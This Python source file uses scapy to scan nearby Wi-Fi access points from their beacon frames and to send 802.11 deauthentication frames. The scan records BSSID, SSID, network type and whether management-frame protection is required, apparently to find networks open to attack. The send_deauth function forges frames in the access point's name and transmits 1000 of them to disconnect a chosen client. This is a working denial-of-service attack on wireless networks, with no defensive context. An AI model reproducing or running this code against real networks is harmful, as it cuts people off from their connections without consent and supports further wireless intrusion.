import scapy.all as scapy
from info import get_network_type, is_pmf_required

def scan_devices(iface):
    devices = []
    
    def packet_handler(pkt):
        if pkt.haslayer(scapy.Dot11Beacon) or pkt.haslayer(scapy.Dot11ProbeResp):
            bssid = pkt[scapy.Dot11].addr2
            
            # Safely decode SSID, handle hidden networks
            try:
                ssid_bytes = pkt[scapy.Dot11Elt].info
                ssid = ssid_bytes.decode('utf-8', errors='ignore').strip()
                if not ssid:
                    ssid = "<Hidden Network>"
            except Exception:
                ssid = "<Hidden Network>"
            
            net_type = get_network_type(pkt)
            pmf_required = is_pmf_required(pkt)
            
            # Check if we already have this BSSID
            if not any(device['bssid'] == bssid for device in devices):
                devices.append({
                    'bssid': bssid,
                    'ssid': ssid,
                    'type': net_type,
                    'pmf_required': pmf_required
                })

    print("[dim]Listening for Beacon frames... (10 seconds)[/dim]")
    scapy.sniff(iface=iface, prn=packet_handler, timeout=10)
    return devices

def send_deauth(ap_mac, client_mac, iface):
    # Craft the 802.11 Deauthentication frame
    dot11 = scapy.Dot11(addr1=client_mac, addr2=ap_mac, addr3=ap_mac)
    packet = scapy.RadioTap() / dot11 / scapy.Dot11Deauth(reason=7)

    # count = 0 is infinite, but dangerous.
    scapy.sendp(packet, iface=iface, count=1000, inter=0.1)